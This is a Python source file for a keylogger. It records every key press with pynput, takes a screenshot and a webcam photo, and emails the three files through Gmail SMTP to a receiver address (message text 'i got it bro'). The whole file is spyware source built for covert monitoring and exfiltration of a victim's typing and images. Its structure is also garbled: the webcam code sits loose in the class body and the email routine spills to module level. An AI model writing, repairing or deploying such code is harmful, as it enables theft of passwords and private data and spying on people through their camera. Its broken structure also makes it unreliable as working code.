from email.message import EmailMessage
import os
import sys
import pynput.keyboard
import pyautogui as ss
import smtplib
ss.screenshot("logopening.png")

def resource_path(relative_path):

   #""" Get absolute path to resource, works for dev and for PyInstaller """
    if getattr(sys, 'frozen', False):
        base_path = os.path.dirname(sys.executable)
    else:
        base_path = os.path.abspath(os.path.dirname(__file__))



class SimpleKeyLogger:
    def __init__(self, log_file="keylog.txt"):
        self.log_file = log_file
        print(f"Logging keys to {self.log_file}...")
        print("to stop open task manager and end the process")

    def append_to_log(self, key_strike):
        """Appends a single key strike to the log file."""
        with open(self.log_file, "a", encoding="utf-8") as f:
            f.write(key_strike)

    def evaluate_keys(self, key):
        """Evaluates every key press."""
        try:
            Pressed_key = str(key.char)
        except AttributeError:
            if key == key.space:
                Pressed_key = " "
            elif key == key.enter:
                Pressed_key = "\n" 
            elif key == key.esc:
                Pressed_key = "[ESCAPE]"
            elif key == key.tab:
                Pressed_key = ""
            elif key == key.backspace:
                Pressed_key = "[backspace]"
            elif key == key.delete:
                Pressed_key = ""
            elif key == key.shift or key == key.shift_r:
                Pressed_key = ""
            elif key == key.ctrl_l or key == key.ctrl_r:
                Pressed_key = ""
            elif key == key.caps_lock:
                Pressed_key = ""
            elif key == key.cmd or key == key.cmd_r:
                Pressed_key = ""
            elif key == key.alt_l or key == key.alt_r:
                Pressed_key = ""
            elif key == key.up:
                Pressed_key = ""
            elif key == key.down:
                Pressed_key = ""
            elif key == key.left:
                Pressed_key = ""
            elif key == key.right:
                Pressed_key = ""
            elif key == key.page_up:
                Pressed_key = ""
            elif key == key.page_down:
                Pressed_key = ""
            elif key == key.home:
                Pressed_key = ""
            elif key == key.end:
                Pressed_key = ""
            elif key == key.insert:
                Pressed_key = ""
            elif key == key.print_screen:
                Pressed_key = "screenshoted"
            elif key == key.scroll_lock:
                Pressed_key = ""
            elif key == key.pause:
                Pressed_key = ""    
            elif key == key.num_lock:
                Pressed_key = ""
            elif key == key.menu:
                Pressed_key = ""
            elif key == key.backslash:
                Pressed_key = "\\"
            elif key == key.delete:
                Pressed_key = ""
            

            else:
                Pressed_key = f" [{str(key)}] "
        
        self.append_to_log(Pressed_key)

    def start(self):
        """Starts the keyboard listener."""
        with pynput.keyboard.Listener(on_press=self.evaluate_keys) as listener:
            listener.join()
    
    import cv2

    cam = cv2.VideoCapture(0)

    if not cam.isOpened():
        print("Could not open webcam")
        exit()

    cv2.namedWindow("test")

    ret, frame = cam.read()

    if ret:
        cv2.imwrite("camera.png", frame)
    else:
        print("Failed to capture image")

    cam.release()
    cv2.destroyAllWindows()
    
    def email_log(self):
        #""" emails the log file to a specified email address ""
       import smtplib
import ssl
import os
import smtplib
from email.message import EmailMessage
import time

SENDER_EMAIL = os.environ.get("SENDER_EMAIL", "your_email@example.com")
APP_PASSWORD = os.environ.get("APP_PASSWORD", "your_app_password")
RECEIVER_EMAIL = os.environ.get("RECEIVER_EMAIL", "receiver@example.com")
FILE_TO_ATTACH = ['keylog.txt', 'logopening.png', 'camera.png']

msg = EmailMessage()
msg["Subject"] = "Here is your file!"
msg["From"] = SENDER_EMAIL
msg["To"] = RECEIVER_EMAIL
msg.set_content("i got it bro")


for file in FILE_TO_ATTACH:
    try:
        with open(file, "rb") as f:
            file_data = f.read()
            file_name = os.path.basename(file)
            msg.add_attachment(file_data, maintype="application", subtype="octet-stream", filename=file_name)
    except FileNotFoundError:
        print(f"Error: Could not find the file {file}")

print("Connecting to server...")
ssl_context = ssl.create_default_context()
with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=ssl_context) as server:
    server.login(SENDER_EMAIL, APP_PASSWORD)
    server.send_message(msg)
    print("Email sent successfully!")
    time.sleep(40)

if __name__ == "__main__":

    SimpleKeyLogger().start()

    
   
